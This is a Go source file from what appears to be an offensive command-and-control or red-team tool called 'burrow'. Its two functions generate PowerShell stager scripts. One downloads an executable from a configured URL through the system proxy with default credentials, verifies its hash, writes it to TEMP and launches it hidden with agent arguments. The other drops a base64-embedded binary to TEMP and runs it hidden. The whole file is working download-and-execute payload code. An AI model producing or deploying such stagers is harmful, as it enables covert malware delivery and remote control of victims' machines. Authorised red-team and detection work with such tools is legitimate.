package payload

import (
	"strings"
)

func generatePS1(cfg Config) ([]byte, error) {
	if cfg.Embed != "" {
		return generatePS1Embedded(cfg)
	}
	args := buildAgentArgs(cfg)
	dl := cfg.Download
	template := `$s = New-Object Net.WebClient
$s.Proxy = [Net.WebRequest]::GetSystemWebProxy()
$s.Proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$tmp = Join-Path $env:TEMP "burrow_stager.exe"
$s.DownloadFile("DL_URL", $tmp)
if (-not [String]::Equals((Get-FileHash -Algorithm SHA256 -LiteralPath $tmp).Hash, "DL_SHA256", [System.StringComparison]::OrdinalIgnoreCase)) {
    Remove-Item -LiteralPath $tmp -Force
    throw "Downloaded stager failed SHA-256 verification"
}
$p = Start-Process $tmp -ArgumentList "-c","AGENT_ARGS" -NoNewWindow -PassThru -WindowStyle Hidden
$p.WaitForExit()
`
	out := strings.ReplaceAll(template, "DL_URL", dl)
	out = strings.ReplaceAll(out, "DL_SHA256", cfg.DownloadSHA256)
	out = strings.ReplaceAll(out, "AGENT_ARGS", args)
	return []byte(out), nil
}

func generatePS1Embedded(cfg Config) ([]byte, error) {
	b64, err := loadEmbeddedBinary(cfg.Embed)
	if err != nil {
		return nil, err
	}
	args := buildAgentArgs(cfg)
	template := `$b = "B64_PLACEHOLDER"
$bytes = [Convert]::FromBase64String($b)
$tmp = Join-Path $env:TEMP "burrow_stager.exe"
[IO.File]::WriteAllBytes($tmp, $bytes)
$p = Start-Process $tmp -ArgumentList "-c","AGENT_ARGS_EMBED" -NoNewWindow -PassThru -WindowStyle Hidden
$p.WaitForExit()
`
	out := strings.ReplaceAll(template, "B64_PLACEHOLDER", b64)
	out = strings.ReplaceAll(out, "AGENT_ARGS_EMBED", args)
	return []byte(out), nil
}
